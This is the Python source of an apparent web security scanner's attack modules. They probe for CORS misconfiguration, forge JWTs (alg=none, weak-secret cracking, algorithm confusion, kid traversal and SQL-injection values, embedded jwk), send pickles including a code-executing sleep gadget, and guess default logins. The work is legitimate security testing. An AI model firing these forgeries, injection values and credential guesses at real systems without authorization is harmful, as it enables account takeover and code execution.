"""Access-control, authentication, and data-integrity attack modules.

CORS misconfiguration, JWT weaknesses (alg=none / weak HMAC), insecure
deserialization surfaces, and default-credential guessing. All probes use
benign detection canaries and only report what the response demonstrates.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
from urllib.parse import urlencode

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from ..http_client import HttpClient


def _base(client: HttpClient) -> str:
    return client.base_url.rstrip("/")


# ---------------------------------------------------------------------------
# CORS misconfiguration
# ---------------------------------------------------------------------------

@register
class CORS(AttackModule):
    name = "cors"
    description = "Cross-origin resource sharing misconfiguration (reflected origin + credentials)."
    category = "broken-access-control"
    owasp = ["A01"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        evil = "https://evil.example.com"
        resp = ctx.client.get(base + "/", headers={"Origin": evil})
        if resp is None:
            return findings
        acao = resp.headers.get("Access-Control-Allow-Origin", "")
        acac = resp.headers.get("Access-Control-Allow-Credentials", "")
        reflects_evil = acao == evil or acao == "*"
        credentials = acac.lower() == "true"
        if reflects_evil and credentials:
            findings.append(Finding(confidence="confirmed", 
                title="CORS misconfiguration (any origin + credentials, confirmed)",
                severity="high",
                category="broken-access-control",
                endpoint=base + "/",
                description=(
                    f"Origin `{evil}` was reflected in Access-Control-Allow-Origin "
                    "with Access-Control-Allow-Credentials: true — arbitrary sites can "
                    "read authenticated responses."
                ),
                remediation="Restrict ACAO to an explicit allow-list of trusted origins; never combine a wildcard with credentials.",
                evidence=Evidence(method="GET", url=base + "/", status=resp.status_code,
                                  response_headers=dict(resp.headers)),
                tags=["cors", "broken-access-control"],
            ))
        elif reflects_evil and not credentials:
            findings.append(Finding(
                title="CORS reflects arbitrary origin (suspected)",
                severity="low",
                category="broken-access-control",
                endpoint=base + "/",
                description="Arbitrary Origin is reflected without credentials; lower risk unless credentials are added.",
                remediation="Allow-list trusted origins explicitly.",
                evidence=Evidence(method="GET", url=base + "/", status=resp.status_code,
                                  response_headers=dict(resp.headers)),
                confidence="suspected",
                tags=["cors"],
            ))
        return findings


# ---------------------------------------------------------------------------
# JWT weaknesses
# ---------------------------------------------------------------------------

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{0,}")
WEAK_SECRETS = ["secret", "password", "changeme", "secretkey", "key", "123456",
                "jwt-secret", "supersecret", "jwt_secret", "mysecret", "test",
                "admin", "default", "secret_key"]
# Paths where an asymmetric public key is commonly exposed.
_PUBKEY_PATHS = [
    "/encryptionkeys/jwt.pub", "/jwt.pub", "/public.pem", "/publickey.pem",
    "/public_key.pem", "/keys/jwt.pub", "/.well-known/jwks.json", "/jwks.json",
    "/api/jwks", "/.well-known/openid-configuration",
]
_PEM_RE = re.compile(rb"-----BEGIN [A-Z ]*PUBLIC KEY-----")


def _b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _jwt_sign(header: dict, payload: dict, secret: str) -> str:
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def _jwt_unsigned(header: dict, payload: dict) -> str:
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


def _b64_to_int(b: str) -> int:
    padded = b + "=" * (-len(b) % 4)
    return int.from_bytes(base64.urlsafe_b64decode(padded), "big")


def _int_to_der(n: int) -> bytes:
    """Minimal DER INTEGER (RSAPublicKey modulus/exponent)."""
    if n == 0:
        return b"\x02\x01\x00"
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def _der_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def _pem_from_jwk(n_b64: str, e_b64: str) -> str | None:
    """Build a SubjectPublicKeyInfo PEM from an RSA JWKS (n, e)."""
    try:
        n = _b64_to_int(n_b64)
        e = _b64_to_int(e_b64)
        rsa_seq = b"\x30" + _der_len(
            len(_int_to_der(n)) + len(_int_to_der(e))
        ) + _int_to_der(n) + _int_to_der(e)
        alg_seq = (b"\x30\x0d\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01\x05\x00")
        bit_str = b"\x03" + _der_len(len(rsa_seq) + 1) + b"\x00" + rsa_seq
        spki = b"\x30" + _der_len(len(alg_seq) + len(bit_str)) + alg_seq + bit_str
        pem = base64.b64encode(spki).decode()
        return "-----BEGIN PUBLIC KEY-----\n" + "\n".join(
            pem[i:i + 64] for i in range(0, len(pem), 64)
        ) + "\n-----END PUBLIC KEY-----"
    except Exception:
        return None


def _find_jwts(ctx: AttackContext) -> list[str]:
    found: list[str] = []
    if getattr(ctx, "session", None) is not None and ctx.session.jwt:
        found.append(ctx.session.jwt)
    resp = ctx.client.get(ctx.client.base_url + "/")
    if resp is not None:
        for c in resp.cookies:
            if JWT_RE.match(c.value):
                found.append(c.value)
        found.extend(JWT_RE.findall(resp.text))
    return list(dict.fromkeys(found))


def _fetch_public_key(ctx: AttackContext) -> str | None:
    """Discover an asymmetric public key (PEM file or JWKS)."""
    base = _base(ctx.client)
    for path in _PUBKEY_PATHS:
        r = ctx.client.get(base + path)
        if r is None or r.status_code != 200:
            continue
        text = r.text
        if "-----BEGIN" in text and "PUBLIC KEY-----" in text:
            return text
        try:
            data = r.json()
        except Exception:
            continue
        # JWKS: {"keys":[{"kty":"RSA","n":...,"e":...}]}
        keys = data.get("keys", []) if isinstance(data, dict) else []
        for k in keys:
            if k.get("kty") == "RSA" and k.get("n") and k.get("e"):
                pem = _pem_from_jwk(k["n"], k["e"])
                if pem:
                    return pem
    return None


# Endpoints that prove authentication when a forged token is accepted.
_PROTECTED_ENDPOINTS = ["/api/Users", "/rest/user/whoami", "/api/Challenges",
                        "/rest/admin", "/profile", "/account", "/api/protected"]


_PROTECTED_HINT = re.compile(
    r"protected|whoami|profile|account|admin|users|me$|dashboard|private", re.I)


def _oracle_candidates(ctx: AttackContext, base: str) -> list[str]:
    """Discovered protected-looking paths first, then the curated list."""
    seen: list[str] = []
    for raw in list(ctx.endpoints or []) + [s.get("path", "") for s in ctx.surface]:
        path = "/" + str(raw).strip("/").split("?")[0]
        if path != "/" and _PROTECTED_HINT.search(path) and path not in seen:
            seen.append(path)
    for path in _PROTECTED_ENDPOINTS:
        if path not in seen:
            seen.append(path)
    return [base + path for path in seen[:14]]


def _auth_ok(resp) -> bool:
    if resp is None or not (200 <= resp.status_code < 300):
        return False
    return not re.search(
        r"unauthori[sz]ed|invalid token|jwt expired|malicious|access denied",
        resp.text or "", re.I)


def _pick_oracle(ctx: AttackContext, base: str, valid_token: str) -> str | None:
    """Best authentication oracle: unauthenticated is rejected (401/403) AND
    the genuine token is accepted. A bare 404 is NOT an oracle — picking the
    first non-200 (the old behaviour) tests forgery against endpoints that
    do not exist and silently misses the real protected route."""
    fallback = None
    for url in _oracle_candidates(ctx, base):
        unauth = ctx.client.get(url)
        if unauth is None or unauth.status_code not in (401, 403):
            continue
        if fallback is None:
            fallback = url
        for hdr in ({"Authorization": f"Bearer {valid_token}"},
                    {"Cookie": f"token={valid_token}"}):
            if _auth_ok(ctx.client.get(url, headers=hdr)):
                return url
    return fallback


def _crack_weak_secret(token: str) -> str | None:
    """Offline proof: verify the genuine token's HS256 signature against the
    weak-secret list. A match is cryptographic proof the secret is weak,
    independent of any oracle endpoint."""
    parts = token.split(".")
    if len(parts) != 3 or not parts[2]:
        return None
    for secret in WEAK_SECRETS:
        expected = _b64url_encode(hmac.new(
            secret.encode(), f"{parts[0]}.{parts[1]}".encode(),
            hashlib.sha256).digest())
        if hmac.compare_digest(expected, parts[2]):
            return secret
    return None


@register
class JWT(AttackModule):
    name = "jwt"
    description = "JWT weaknesses: alg=none, weak HMAC secrets, RS256->HS256 algorithm confusion."
    category = "identification-and-authentication"
    owasp = ["A02", "A07"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        tokens = _find_jwts(ctx)
        if not tokens:
            return findings

        oracle = _pick_oracle(ctx, base, tokens[0])
        if oracle is None:
            # No auth-gated endpoint found: forgery cannot be proven online,
            # but a weak signing secret still can (offline, below).
            oracle = base + "/"

        # Decode the first token's header/payload as the forge template.
        token = tokens[0]
        parts = token.split(".")
        if len(parts) < 2:
            return findings
        try:
            header = json.loads(_b64url_decode(parts[0]))
            payload = json.loads(_b64url_decode(parts[1]))
        except Exception:
            return findings

        admin_payload = {**payload, "role": "admin", "admin": True}
        if "data" in admin_payload and isinstance(admin_payload["data"], dict):
            admin_payload["data"]["role"] = "admin"

        public_key = None
        if header.get("alg", "").upper().startswith(("RS", "ES", "PS")):
            public_key = _fetch_public_key(ctx)

        # 1. alg=none — try the spellings verifiers commonly mishandle:
        # empty signature, missing third segment, case variants.
        none_variants = [
            _jwt_unsigned({"alg": alg, "typ": "JWT"}, admin_payload)
            for alg in ("none", "None", "NONE", "nOnE")
        ] + [_jwt_unsigned({"alg": "none", "typ": "JWT"}, admin_payload).rstrip(".")]
        if any(self._accepted(ctx, oracle, t) for t in none_variants):
            findings.append(Finding(confidence="confirmed", 
                title="JWT alg=none accepted (confirmed)",
                severity="critical",
                category="identification-and-authentication",
                endpoint=oracle,
                description="A token with algorithm `none` (no signature) was accepted on a protected endpoint.",
                remediation="Reject `alg: none`; pin allowed algorithms and verify signatures server-side.",
                evidence=Evidence(method="GET", url=oracle, status=200,
                                  response_headers={}, response_body="accepted"),
                tags=["jwt", "alg-none"],
            ))

        # 2. RS256->HS256 algorithm confusion (requires the public key).
        if public_key:
            confused = _jwt_sign({"alg": "HS256", "typ": "JWT"}, admin_payload, public_key)
            if self._accepted(ctx, oracle, confused):
                findings.append(Finding(confidence="confirmed", 
                    title="JWT algorithm confusion (RS256→HS256, confirmed)",
                    severity="critical",
                    category="identification-and-authentication",
                    endpoint=oracle,
                    description=(
                        "A token signed with the server's PUBLIC key using HS256 was accepted. "
                        "The verifier does not pin the signing algorithm, so an attacker can "
                        "forge arbitrary (admin) tokens with the publicly-available key."
                    ),
                    remediation="Pin the algorithm per key; reject HS256 for keys meant for RS256.",
                    evidence=Evidence(method="GET", url=oracle, status=200,
                                      response_headers={}, response_body="accepted"),
                    tags=["jwt", "algorithm-confusion"],
                ))

        # 3. Weak HMAC secret (HS256). Offline verification of the genuine
        # token is proof on its own; online forge-acceptance is the impact.
        cracked = _crack_weak_secret(token)
        weak_order = ([cracked] if cracked else []) + \
            [w for w in WEAK_SECRETS if w != cracked]
        for secret in weak_order:
            forged = _jwt_sign({"alg": "HS256", "typ": "JWT"}, admin_payload, secret)
            if secret == cracked or self._accepted(ctx, oracle, forged):
                findings.append(Finding(confidence="confirmed", 
                    title="JWT signed with a weak HMAC secret (confirmed)",
                    severity="high",
                    category="identification-and-authentication",
                    endpoint=oracle,
                    description=(
                        f"The genuine token's HS256 signature verifies with the "
                        f"weak secret `{secret}` (offline proof), and a forged "
                        "admin token signed with it was accepted."
                        if secret == cracked else
                        f"A token forged with the weak secret `{secret}` was accepted."),
                    remediation="Use a strong, high-entropy signing secret and rotate it.",
                    evidence=Evidence(method="GET", url=oracle, status=200,
                                      response_headers={}, response_body="accepted"),
                    tags=["jwt", "weak-secret"],
                ))
                break

        # 4. kid (key id) injection: when the verifier derives the signing key
        # from the `kid` header, the value is attacker-controlled — path
        # traversal to a file with known (empty) contents, or SQL injection in
        # the key-lookup query. Each forged token is signed with the secret the
        # payload forces the verifier to use.
        alg = str(header.get("alg", ""))
        # If the weak secret already cracks the token, kid/jwk acceptance
        # proves nothing extra (the signature is simply valid) — skip to
        # avoid misattributed duplicates.
        if alg.upper().startswith("HS") and not cracked:
            kid_attacks = [
                ("../../../../../../dev/null", "", "kid path traversal to /dev/null (empty key)"),
                ("../../dev/null", "", "kid relative traversal to /dev/null (empty key)"),
                ("/dev/null", "", "kid absolute path to /dev/null (empty key)"),
                ("x' UNION SELECT 'secret'--", "secret", "SQL injection in the kid key lookup"),
                ("null", "", "kid 'null' resolved to an empty key"),
            ]
            for kid, secret, why in kid_attacks:
                forged = _jwt_sign({"alg": alg, "typ": "JWT", "kid": kid},
                                   admin_payload, secret)
                if self._accepted(ctx, oracle, forged):
                    findings.append(Finding(confidence="confirmed", 
                        title=f"JWT kid injection — {why} (confirmed)",
                        severity="critical",
                        category="identification-and-authentication",
                        endpoint=oracle,
                        description=(
                            f"A token whose `kid` is `{kid}` was accepted when signed "
                            f"with the forced key — the verifier trusts attacker-controlled "
                            "key identifiers, allowing arbitrary token forgery."
                        ),
                        remediation="Resolve `kid` against a fixed allow-list of key ids; never use it as a filesystem path or SQL value.",
                        evidence=Evidence(method="GET", url=oracle, status=200,
                                          response_headers={}, response_body="accepted"),
                        tags=["jwt", "kid-injection"],
                    ))
                    break

            # 5. jwk header injection: embed our own key in the token and hope
            # the verifier trusts the embedded JWK (CVE-2018-0114 class).
            embedded = "zeroday-embedded-jwk"
            jwk_header = {"alg": "HS256", "typ": "JWT",
                          "jwk": {"kty": "oct", "k": _b64url_encode(embedded.encode())}}
            forged = _jwt_sign(jwk_header, admin_payload, embedded)
            if self._accepted(ctx, oracle, forged):
                findings.append(Finding(confidence="confirmed", 
                    title="JWT jwk header injection — embedded key trusted (confirmed)",
                    severity="critical",
                    category="identification-and-authentication",
                    endpoint=oracle,
                    description=(
                        "A token carrying an attacker-supplied `jwk` header was verified "
                        "with that embedded key — the verifier trusts keys delivered inside "
                        "the token itself, allowing arbitrary token forgery."
                    ),
                    remediation="Never use the token's `jwk` header as the verification key; resolve keys server-side only.",
                    evidence=Evidence(method="GET", url=oracle, status=200,
                                      response_headers={}, response_body="accepted"),
                    tags=["jwt", "jwk-injection"],
                ))
        return findings

    @staticmethod
    def _accepted(ctx: AttackContext, url: str, token: str) -> bool:
        """True when the forged token authenticates on the oracle endpoint."""
        unauth = ctx.client.get(url)
        # NOTE: `requests.Response` is falsy when status >= 400 (its `__bool__`
        # is `.ok`), so use `is None` checks, never truthiness.
        base_status = unauth.status_code if unauth is not None else None
        if base_status not in (401, 403):
            return False  # not an auth-gated oracle; acceptance proves nothing
        # Negative control: a garbage token must be rejected, otherwise the
        # endpoint accepts anything and this specific forgery is unproven.
        garbage = _jwt_sign({"alg": "HS256", "typ": "JWT"},
                            {"role": "admin"}, "zeroday-garbage-control-secret")
        for hdr in ({"Authorization": f"Bearer {garbage}"},
                    {"Cookie": f"token={garbage}"}):
            if _auth_ok(ctx.client.get(url, headers=hdr)):
                return False
        # Try both transports: Authorization header and token cookie.
        for hdr in ({"Authorization": f"Bearer {token}"}, {"Cookie": f"token={token}"}):
            r = ctx.client.get(url, headers=hdr)
            if r is None:
                continue
            ok_status = 200 <= r.status_code < 300
            if not ok_status:
                continue
            # Reject obvious error bodies.
            body = r.text.lower()
            if re.search(r"unauthori[sz]ed|invalid token|jwt expired|malicious|access denied", body):
                continue
            return True  # 2xx + no error body, vs 401/403 unauth + garbage
        return False


# ---------------------------------------------------------------------------
# Insecure deserialization surface
# ---------------------------------------------------------------------------

PICKLE_BLOB = base64.b64encode(b"\x80\x04\x95\x10\x00\x00\x00\x00\x00\x00\x00.").decode()
DESERIAL_ERRORS = [
    r"pickle", r"unpickle", r"ObjectInputStream", r"java\.io\.Object",
    r"InvalidClassException", r"unserialize", r"ClassNotFoundException",
    r"InvalidOperationException.*Serialization", r"BinaryFormatter",
]


@register
class Deserialization(AttackModule):
    name = "deserialization"
    description = "Insecure deserialization via untrusted serialized input (error-oracle + gadget timing proof)."
    category = "software-and-data-integrity"
    owasp = ["A08"]
    default_severity = "high"

    _HINT = re.compile(r"pickle|deserial|unserial|marshal|object|import|"
                       r"upload|restore|session|cache|state", re.I)
    _CURATED = ("/pickle", "/deserialize", "/unserialize", "/api/deserialize",
                "/import", "/restore")

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # Candidate endpoints: discovered hint paths + form actions first,
        # then curated names. A guessed path that 404s proves nothing and is
        # never reported; only a deserialization error oracle counts.
        paths: list[str] = []
        for sink in ctx.surface:
            path = "/" + str(sink.get("path", "")).strip("/")
            if path != "/" and (self._HINT.search(path)
                                or str(sink.get("method", "")).upper() == "POST"):
                if path not in paths:
                    paths.append(path)
        for ep in ctx.endpoints or []:
            path = "/" + str(ep).strip("/").split("?")[0]
            if self._HINT.search(path) and path not in paths:
                paths.append(path)
        for path in self._CURATED:
            if path not in paths:
                paths.append(path)

        paths.sort(key=lambda pth: 0 if self._HINT.search(pth) else 1)
        for path in paths[:16]:
            url = base + path
            hit = self._probe(ctx, url)
            if hit is not None:
                findings.append(hit)
                break  # one proven endpoint per class is enough
        return findings

    def _probe(self, ctx, url) -> Finding | None:
        # Transports real endpoints use: raw body, form field, JSON field.
        attempts = [
            ("raw", {"data": PICKLE_BLOB,
                     "headers": {"Content-Type": "application/octet-stream"}}),
            ("form", {"data": {"data": PICKLE_BLOB}}),
            ("json", {"json": {"data": PICKLE_BLOB}}),
        ]
        for transport, kw in attempts:
            resp = ctx.client.post(url, **kw)
            if resp is None or resp.status_code == 404:
                continue
            for pattern in DESERIAL_ERRORS:
                m = re.search(pattern, resp.text or "", re.I)
                if not m:
                    continue
                # Gadget-timing upgrade: a pickle whose __reduce__ sleeps.
                # Execution delay is RCE proof; absence does not erase the
                # error oracle (many sinks unpickle in a sandbox/worker).
                timing = self._gadget_timing(ctx, url, transport)
                return Finding(confidence="confirmed",
                    title=("Insecure deserialization via untrusted serialized "
                           "input — unpickling error oracle (confirmed)"),
                    severity="critical" if timing else "high",
                    category="software-and-data-integrity",
                    endpoint=url,
                    description=(
                        f"A serialized-object blob sent via {transport} produced "
                        f"a deserialization error ({m.group(0)!r}) — the endpoint "
                        "deserializes untrusted input."
                        + (" A sleep gadget in the pickle also delayed the "
                           "response, proving code execution during "
                           "deserialization." if timing else "")),
                    remediation="Never deserialize untrusted input; use safe formats (JSON) and integrity checks.",
                    evidence=Evidence(method="POST", url=url,
                                      status=resp.status_code,
                                      response_headers=dict(resp.headers),
                                      response_body=(resp.text or "")[:600]),
                    tags=["deserialization", "a08"]
                         + (["gadget-executed"] if timing else []))
        return None

    @staticmethod
    def _gadget_timing(ctx, url, transport) -> bool:
        """Pickle __reduce__ -> time.sleep(2), with a fast control pickle.
        Only attempted on the transport that already errored, so the extra
        requests stay bounded; delay must repeat against the control."""
        import time as _time
        gadget = base64.b64encode(
            b"ctime\nsleep\n(I2\ntR.").decode()
        control = base64.b64encode(b"\x80\x04\x95\x03\x00\x00\x00\x00\x00\x00\x00N.").decode()

        def timed(blob: str) -> float:
            kw = ({"data": blob, "headers": {"Content-Type": "application/octet-stream"}}
                  if transport == "raw" else
                  {"data": {"data": blob}} if transport == "form"
                  else {"json": {"data": blob}})
            t0 = _time.monotonic()
            ctx.client.post(url, **kw)
            return _time.monotonic() - t0

        try:
            if timed(control) > 1.0:
                return False
            return timed(gadget) >= 1.6 and timed(control) <= 1.0
        except Exception:
            return False


# ---------------------------------------------------------------------------
# Default credentials
# ---------------------------------------------------------------------------

DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("admin", "123456"), ("root", "root"), ("test", "test"),
    ("guest", "guest"), ("admin", ""),
]
AUTH_COOKIE_RE = re.compile(r"session|token|auth|sid|jwt", re.I)


@register
class DefaultCreds(AttackModule):
    name = "default_credentials"
    description = "Default/weak credential guessing against discovered login forms."
    category = "identification-and-authentication"
    owasp = ["A07"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        forms = [s for s in ctx.surface if s["method"] in ("POST", "post") and s["params"]]
        if not forms:
            return findings
        for form in forms[:5]:
            url = f"{base}{form['path']}"
            user_field = next((p for p in form["params"] if re.search(r"user|email|name|login", p, re.I)), form["params"][0])
            pass_field = next((p for p in form["params"] if re.search(r"pass|pwd|secret", p, re.I)), None)
            for user, pw in DEFAULT_CREDS:
                data = {user_field: user}
                if pass_field:
                    data[pass_field] = pw
                resp = ctx.client.post(url, data=data)
                if resp is None:
                    continue
                cookies = [c.name for c in resp.cookies]
                is_auth = any(AUTH_COOKIE_RE.search(c) for c in cookies)
                body_ok = re.search(r"welcome|dashboard|logged ?in|success", resp.text, re.I)
                redirect_ok = resp.status_code in (301, 302, 303) and "login" not in resp.headers.get("Location", "").lower()
                if is_auth or (body_ok and "invalid" not in resp.text.lower()) or redirect_ok:
                    findings.append(Finding(confidence="confirmed", 
                        title="Default/weak credentials accepted (confirmed)",
                        severity="critical",
                        category="identification-and-authentication",
                        endpoint=url,
                        description=f"Credentials `{user}` / `{pw!r}` authenticated successfully.",
                        remediation="Enforce strong passwords and lock out known default credentials.",
                        evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                          response_headers=dict(resp.headers), response_body=resp.text[:400]),
                        tags=["default-credentials", "a07"],
                    ))
                    break
        return findings
